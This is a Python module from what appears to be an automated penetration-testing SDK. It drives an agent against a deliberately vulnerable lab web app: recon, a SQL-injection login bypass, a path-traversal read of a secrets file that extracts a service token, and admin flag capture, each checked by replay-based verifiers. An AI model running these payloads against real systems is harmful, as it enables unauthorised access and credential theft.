"""Web capability pack: HTTP recon, auth bypass, path traversal, admin flag.

The pack is a reference implementation of the SDK.  It shows the division of
labour the project is built on:

* the **adapter** makes requests and reports what it saw (request, response,
  replay specification, output values);
* the **verifiers** decide whether what was seen actually proves the fact.  In
  particular ``web.session.proven`` does not trust the login response: it replays
  the capture and then checks that the issued cookie really authorises
  ``/admin``.  The decoy endpoint in the lab returns ``200 OK`` and a cookie, and
  is refuted for exactly that reason.
"""

from __future__ import annotations

import json
import re
import threading
from typing import Any, Mapping
from urllib.parse import urlencode, urljoin, urlsplit

from ..kernel.actions import Action, Risk
from ..kernel.errors import ExecutionError
from ..kernel.evidence import normalise_http
from ..kernel.facts import ArgSpec, FactPattern, FactType
from ..kernel.verifiers import (
    Check,
    ReplayContext,
    Verification,
    VerifierRegistry,
    decide,
    observed_args,
    replay_check,
)
from .base import ActionResult, CapabilityPack, PackContext

__all__ = ["WebPack", "WebAdapter", "WEB_FACT_TYPES", "WEB_ACTIONS", "PACK_ID"]

PACK_ID = "web"
_TITLE_RE = re.compile(r"<title>(?P<title>[^<]{0,200})</title>", re.IGNORECASE)
_FLAG_RE = re.compile(r"HEX\{[A-Za-z0-9_]+\}")
_SQLI_PAYLOAD = "' OR '1'='1"


WEB_FACT_TYPES: tuple[FactType, ...] = (
    FactType(
        "web",
        "target",
        (ArgSpec("url", "url"),),
        doc="A web target handed to the agent by the operator or discovered",
        severity="info",
    ),
    FactType(
        "web",
        "http_service",
        (ArgSpec("url", "url"), ArgSpec("title", "text")),
        doc="An HTTP service that answered with a readable page",
        severity="low",
    ),
    FactType(
        "web",
        "authenticated_session",
        (ArgSpec("url", "url"), ArgSpec("principal", "principal")),
        doc="A session that actually authorises privileged web functionality",
        severity="high",
    ),
    FactType(
        "web",
        "file_read",
        (ArgSpec("url", "url"), ArgSpec("path", "path")),
        doc="A file outside the web root that the application returned",
        severity="medium",
    ),
    FactType(
        "web",
        "missing_headers",
        (ArgSpec("url", "url"), ArgSpec("names", "text")),
        doc="Response omits recommended security headers (comma separated, sorted)",
        severity="medium",
    ),
    FactType(
        "web",
        "admin_flag",
        (ArgSpec("url", "url"), ArgSpec("value", "text")),
        doc="The lab's proof-of-access marker inside the admin area",
        severity="critical",
    ),
)


#: cookie name the lab issues for an authenticated session (see the lab web app);
#: anything else a login endpoint hands back is not a session and is not kept
_SESSION_COOKIE_PREFIX = "hex_session"

#: recommended response headers checked by ``web.security_headers``
RECOMMENDED_HEADERS = (
    "content-security-policy",
    "x-content-type-options",
    "x-frame-options",
    "referrer-policy",
    "permissions-policy",
    "strict-transport-security",  # https only
)


def missing_security_headers(headers: Mapping[str, str], url: str) -> list[str]:
    """Which recommended headers are absent, sorted and deterministic.

    HSTS is only expected over TLS, so plain-HTTP targets are not penalised for
    omitting it (and a finding never claims otherwise).
    """
    present = {str(k).lower() for k in headers}
    https = str(url).lower().startswith("https://")
    return sorted(
        name
        for name in RECOMMENDED_HEADERS
        if name not in present and (name != "strict-transport-security" or https)
    )


WEB_ACTIONS: tuple[Action, ...] = (
    Action(
        id="web.recon",
        domain="web",
        pack=PACK_ID,
        summary="Fetch the landing page and record the service title",
        preconditions=(FactPattern("web", "target", ("$url",)),),
        effects=(FactPattern("web", "http_service", ("$url", "$title")),),
        params=(ArgSpec("url", "url"),),
        verifier="web.recon.proven",
        risk=Risk.LOW,
        cost=1.0,
        tags=("recon",),
    ),
    Action(
        id="web.session_guess",
        domain="web",
        pack=PACK_ID,
        summary="Try the legacy login endpoint and adopt whatever cookie it returns",
        preconditions=(FactPattern("web", "http_service", ("$url", "$title")),),
        effects=(FactPattern("web", "authenticated_session", ("$url", "$principal")),),
        params=(ArgSpec("url", "url"),),
        verifier="web.session.proven",
        risk=Risk.LOW,
        cost=1.0,
        tags=("auth", "decoy"),
    ),
    Action(
        id="web.login_bypass",
        domain="web",
        pack=PACK_ID,
        summary="Authenticate with a SQL-injection payload against /login",
        preconditions=(FactPattern("web", "http_service", ("$url", "$title")),),
        effects=(FactPattern("web", "authenticated_session", ("$url", "$principal")),),
        params=(ArgSpec("url", "url"),),
        verifier="web.session.proven",
        risk=Risk.MEDIUM,
        cost=2.0,
        tags=("auth", "injection"),
    ),
    Action(
        id="web.path_traversal",
        domain="web",
        pack=PACK_ID,
        summary="Read ../secrets/config.json through the file endpoint",
        preconditions=(
            FactPattern("web", "authenticated_session", ("$url", "$session_principal")),
        ),
        effects=(
            FactPattern("identity", "credential", ("$ops_principal", "$secret")),
            FactPattern("web", "file_read", ("$url", "secrets/config.json")),
        ),
        params=(ArgSpec("url", "url"),),
        verifier="web.traversal.proven",
        risk=Risk.MEDIUM,
        cost=2.0,
        tags=("disclosure", "pivot"),
    ),
    Action(
        id="web.security_headers",
        domain="web",
        pack=PACK_ID,
        summary="Fetch the page and record which security headers it omits",
        preconditions=(FactPattern("web", "target", ("$url",)),),
        effects=(FactPattern("web", "missing_headers", ("$url", "$names")),),
        params=(ArgSpec("url", "url"),),
        verifier="web.headers.proven",
        risk=Risk.LOW,
        cost=1.0,
        tags=("recon", "hardening"),
    ),
    Action(
        id="web.admin_flag",
        domain="web",
        pack=PACK_ID,
        summary="Read /admin/flag with the session",
        preconditions=(
            FactPattern("web", "authenticated_session", ("$url", "$principal")),
        ),
        effects=(FactPattern("web", "admin_flag", ("$url", "$value")),),
        params=(ArgSpec("url", "url"),),
        verifier="web.flag.proven",
        risk=Risk.MEDIUM,
        cost=1.0,
        tags=("objective",),
    ),
)


# --------------------------------------------------------------------------- #
# adapter
# --------------------------------------------------------------------------- #


class WebAdapter:
    """Executes web actions and can replay any HTTP exchange it produced."""

    pack_id = PACK_ID

    def __init__(self, ctx: PackContext) -> None:
        self.ctx = ctx
        self.http = ctx.http
        # Sessions are adapter state, keyed by origin, and shared by every worker:
        # the pool calls this adapter concurrently, so it is written under a lock
        # and only a real session cookie may replace an existing one.  Storing any
        # ``set-cookie`` at all would let the ``web.session_guess`` decoy (which the
        # lab answers with a useless legacy cookie) clobber the session that
        # ``web.login_bypass`` just earned - a race that silently turns a provable
        # finding into an inconclusive one.
        self._lock = threading.RLock()
        self.sessions: dict[str, tuple[str, str]] = {}

    # -- plumbing ---------------------------------------------------------- #

    def execute(self, action_id: str, bindings: Mapping[str, str]) -> ActionResult:
        if action_id == "web.recon":
            return self._recon(bindings)
        if action_id in {"web.login_bypass", "web.session_guess"}:
            return self._login(action_id, bindings)
        if action_id == "web.path_traversal":
            return self._traversal(bindings)
        if action_id == "web.security_headers":
            return self._security_headers(bindings)
        if action_id == "web.admin_flag":
            return self._admin_flag(bindings)
        raise ValueError(f"web pack cannot execute {action_id}")

    def replay(self, spec: Mapping[str, Any]) -> Mapping[str, Any]:
        if spec.get("kind") != "http":
            raise ValueError(f"web pack cannot replay kind {spec.get('kind')!r}")
        request, response, _ = self._exchange(
            str(spec["method"]),
            str(spec["url"]),
            body=spec.get("body") or None,
            headers=dict(spec.get("headers") or {}),
            action="replay",
        )
        return {"request": request, "response": response}

    def _exchange(
        self,
        method: str,
        url: str,
        *,
        body: str | None = None,
        headers: Mapping[str, str] | None = None,
        action: str = "web",
    ):
        headers = dict(headers or {})
        resp = self.http.request(
            method,
            url,
            content=body.encode() if body else None,
            headers=headers,
            agent_action=f"{PACK_ID}.{action}",
        )
        request = {
            "kind": "http",
            "method": method.upper(),
            "url": url,
            "headers": dict(sorted((k.lower(), v) for k, v in headers.items())),
            "body": body or "",
        }
        response = normalise_http(
            status=resp.status_code,
            headers=resp.headers.multi_items(),
            body=resp.text,
        )
        return request, response, resp

    def _result(self, request, response, *, method, url, body, headers, outputs, resp, detail="") -> ActionResult:
        return ActionResult(
            kind="http_exchange",
            request=request,
            response=response,
            replay={
                "kind": "http",
                "targets": [{"kind": "url", "value": url}],
                "method": method.upper(),
                "url": url,
                "headers": dict(headers or {}),
                "body": body or "",
            },
            outputs=outputs,
            detail=detail,
        )

    @staticmethod
    def _base(url: str) -> str:
        parts = urlsplit(url)
        return f"{parts.scheme}://{parts.netloc}/"

    def _cookie_header(self, base: str) -> dict[str, str]:
        with self._lock:
            token = self.sessions.get(base)
        if token is None:
            raise ExecutionError(
                f"no session for {base}: the login this action depends on did not "
                f"establish one (its precondition is a proven fact, but the endpoint "
                f"granted no usable session cookie)"
            )
        name, value = token
        return {"cookie": f"{name}={value}"}

    def _remember_session(self, base: str, cookie: str) -> str:
        """Record a *session* cookie; return the principal the endpoint named."""
        name, _, rest = cookie.partition("=")
        name = name.strip()
        value = rest.split(";", 1)[0]
        if not cookie or not name.startswith(_SESSION_COOKIE_PREFIX):
            return ""
        with self._lock:
            self.sessions[base] = (name, value)
        return name

    # -- actions ----------------------------------------------------------- #

    def _recon(self, bindings: Mapping[str, str]) -> ActionResult:
        url = bindings["url"]
        request, response, resp = self._exchange("GET", url, action="recon")
        match = _TITLE_RE.search(resp.text)
        title = match.group("title").strip() if match else ""
        return self._result(
            request, response, method="GET", url=url, body=None, headers=None,
            outputs={"title": title}, resp=resp,
        )

    def _security_headers(self, bindings: Mapping[str, str]) -> ActionResult:
        url = bindings["url"]
        request, response, _ = self._exchange("GET", url, action="security_headers")
        missing = missing_security_headers(response.get("headers", {}), url)
        return self._result(
            request,
            response,
            method="GET",
            url=url,
            body=None,
            headers=None,
            outputs={"names": ",".join(missing) or "none"},
            resp=None,
            detail=f"{len(missing)} recommended header(s) missing",
        )

    def _login(self, action_id: str, bindings: Mapping[str, str]) -> ActionResult:
        url = bindings["url"]
        base = self._base(url)
        if action_id == "web.login_bypass":
            target = urljoin(base, "login")
            body = urlencode({"username": _SQLI_PAYLOAD, "password": "x"})
            headers = {"content-type": "application/x-www-form-urlencoded"}
        else:
            target = urljoin(base, "legacy-login?user=admin")
            body = None
            headers = {}
        request, response, resp = self._exchange(
            "POST" if body else "GET", target, body=body, headers=headers, action=action_id
        )
        cookie = response.get("headers", {}).get("set-cookie", "")
        principal = ""
        if cookie:
            # the endpoint names the principal whether or not the cookie it hands
            # back is a real session; the verifier decides that, the adapter only
            # reports what the response said
            try:
                principal = str(json.loads(resp.text).get("user", "") or "")
            except (ValueError, AttributeError):
                principal = ""
            self._remember_session(base, cookie)
        return self._result(
            request, response, method="POST" if body else "GET", url=target, body=body,
            headers=headers, outputs={"principal": principal}, resp=resp,
            detail=f"cookie from {base}: {'present' if cookie else 'absent'}",
        )

    def _traversal(self, bindings: Mapping[str, str]) -> ActionResult:
        url = bindings["url"]
        base = self._base(url)
        headers = self._cookie_header(base)
        target = urljoin(base, "files?path=../secrets/config.json")
        request, response, resp = self._exchange("GET", target, headers=headers, action="traversal")
        try:
            data = json.loads(resp.text)
        except ValueError:
            data = {}
        return self._result(
            request, response, method="GET", url=target, body=None, headers=headers,
            outputs={
                "ops_principal": str(data.get("principal", "")),
                "secret": str(data.get("token", "")),
            },
            resp=resp,
        )

    def _admin_flag(self, bindings: Mapping[str, str]) -> ActionResult:
        url = bindings["url"]
        base = self._base(url)
        headers = self._cookie_header(base)
        target = urljoin(base, "admin/flag")
        request, response, resp = self._exchange("GET", target, headers=headers, action="admin_flag")
        try:
            data = json.loads(resp.text)
        except ValueError:
            data = {}
        return self._result(
            request, response, method="GET", url=target, body=None, headers=headers,
            outputs={"value": str(data.get("flag", ""))}, resp=resp,
        )


# --------------------------------------------------------------------------- #
# verifiers
# --------------------------------------------------------------------------- #


def _base_from(evidence) -> str:
    url = str(evidence.replay.get("url", ""))
    parts = urlsplit(url)
    return f"{parts.scheme}://{parts.netloc}"


def _json_body(evidence) -> dict:
    excerpt = str(evidence.response.get("body_excerpt", ""))
    try:
        return json.loads(excerpt)
    except ValueError:
        return {}


def _register_web_verifiers(registry: VerifierRegistry) -> None:
    @registry.register("web.recon.proven", version="1", kinds=["http_exchange"])
    def _recon(evidence, ctx: ReplayContext) -> Verification:
        """A page that identifies itself, reproduced on replay."""
        args = observed_args(evidence, "web:http_service") or ["", ""]
        body = str(evidence.response.get("body_excerpt", ""))
        checks = [
            replay_check(ctx),
            Check("status_200", evidence.response.get("status") == 200, f"status {evidence.response.get('status')}"),
            Check("title_present", bool(_TITLE_RE.search(body)), "response carries a <title> element"),
            Check("title_matches", bool(args[1]) and args[1] in body, f"title {args[1]!r} appears in the page"),
        ]
        return decide(
            checks,
            verifier_id="web.recon.proven",
            verifier_version="1",
            evidence=evidence,
            success="landing page captured and reproduced",
            refuted="claim of an identifiable HTTP service is not supported",
            replayed=ctx.replay_match,
        )

    @registry.register("web.session.proven", version="1", kinds=["http_exchange"])
    def _session(evidence, ctx: ReplayContext) -> Verification:
        """Authorisation, not a status code: replay, then use the cookie on /admin."""
        origin = _base_from(evidence)
        cookie = str(evidence.response.get("headers", {}).get("set-cookie", ""))
        checks = [replay_check(ctx)]
        checks.append(
            Check(
                "session_cookie_issued",
                cookie.startswith("hex_session="),
                f"set-cookie: {cookie.split(';')[0] if cookie else 'none'}",
            )
        )
        authorised = False
        detail = "no session cookie to test"
        if cookie.startswith("hex_session="):
            token = cookie.split(";", 1)[0]
            probe = ctx.probe(
                {
                    "kind": "http",
                    "targets": [{"kind": "url", "value": origin + "/admin"}],
                    "method": "GET",
                    "url": origin + "/admin",
                    "headers": {"cookie": token},
                    "body": "",
                }
            )
            response = probe.get("response", {})
            authorised = response.get("status") == 200 and "admin console" in str(
                response.get("body_excerpt", "")
            )
            detail = f"/admin with the cookie returned {response.get('status')}"
        checks.append(Check("admin_authorised", authorised, detail))
        return decide(
            checks,
            verifier_id="web.session.proven",
            verifier_version="1",
            evidence=evidence,
            success="the issued session really authorises /admin",
            refuted="the endpoint did not grant a usable authenticated session",
            replayed=ctx.replay_match,
        )

    @registry.register("web.traversal.proven", version="1", kinds=["http_exchange"])
    def _traversal(evidence, ctx: ReplayContext) -> Verification:
        """A real file disclosure: JSON config with a token that leaves the web root."""
        args = observed_args(evidence, "identity:credential") or ["", ""]
        data = _json_body(evidence)
        token = str(data.get("token", ""))
        checks = [
            replay_check(ctx),
            Check("status_200", evidence.response.get("status") == 200, f"status {evidence.response.get('status')}"),
            Check("escaped_web_root", bool(data.get("service")), "body is the config file, not a public page"),
            Check("token_present", len(token) >= 8, "config carries a service token"),
            Check("token_matches_fact", token == args[1], "the token in the evidence is the one in the fact"),
        ]
        return decide(
            checks,
            verifier_id="web.traversal.proven",
            verifier_version="1",
            evidence=evidence,
            success="a file outside the web root was disclosed, including a usable token",
            refuted="no file disclosure: the response is not the escaped config file",
            replayed=ctx.replay_match,
        )

    @registry.register("web.headers.proven", version="1", kinds=["http_exchange"])
    def _headers(evidence, ctx: ReplayContext) -> Verification:
        """A header-omission claim: the capture must show the headers missing."""
        args = observed_args(evidence, "web:missing_headers") or ["", ""]
        url = args[0] if args else str(evidence.request.get("url", ""))
        claimed = args[1] if len(args) > 1 else ""
        captured = str(evidence.response.get("headers", {}))
        computed = missing_security_headers(evidence.response.get("headers", {}), url)
        checks = [
            replay_check(ctx),
            Check(
                "claim_matches_capture",
                (",".join(computed) or "none") == claimed,
                f"captured response implies {computed or 'none'}",
            ),
            Check(
                "not_nothing_missing",
                bool(computed),
                "the target really omits at least one recommended header",
            ),
        ]
        return decide(
            checks,
            verifier_id="web.headers.proven",
            verifier_version="1",
            evidence=evidence,
            success=f"missing headers reproduced: {captured}",
            refuted="the target sends the recommended headers; nothing to report",
            replayed=ctx.replay_match,
        )

    @registry.register("web.flag.proven", version="1", kinds=["http_exchange"])
    def _flag(evidence, ctx: ReplayContext) -> Verification:
        args = observed_args(evidence, "web:admin_flag") or ["", ""]
        data = _json_body(evidence)
        value = str(data.get("flag", ""))
        checks = [
            replay_check(ctx),
            Check("status_200", evidence.response.get("status") == 200, f"status {evidence.response.get('status')}"),
            Check("flag_shape", bool(_FLAG_RE.fullmatch(value)), f"flag {value[:12]!r}"),
            Check("flag_matches_fact", value == args[1], "the flag in the evidence is the one in the fact"),
        ]
        return decide(
            checks,
            verifier_id="web.flag.proven",
            verifier_version="1",
            evidence=evidence,
            success="the admin area returned the realm flag",
            refuted="the admin area did not return a flag",
            replayed=ctx.replay_match,
        )


class WebPack(CapabilityPack):
    id = PACK_ID
    name = "Web application testing"
    version = "0.1.0"
    domains = ("web",)
    description = (
        "HTTP recon, session acquisition, path traversal disclosure and admin-area "
        "access against a deliberately vulnerable lab application."
    )

    def fact_types(self) -> tuple[FactType, ...]:
        return WEB_FACT_TYPES

    def actions(self) -> tuple[Action, ...]:
        return WEB_ACTIONS

    def register_verifiers(self, registry: VerifierRegistry) -> None:
        _register_web_verifiers(registry)

    def make_adapter(self, ctx: PackContext) -> WebAdapter:
        return WebAdapter(ctx)
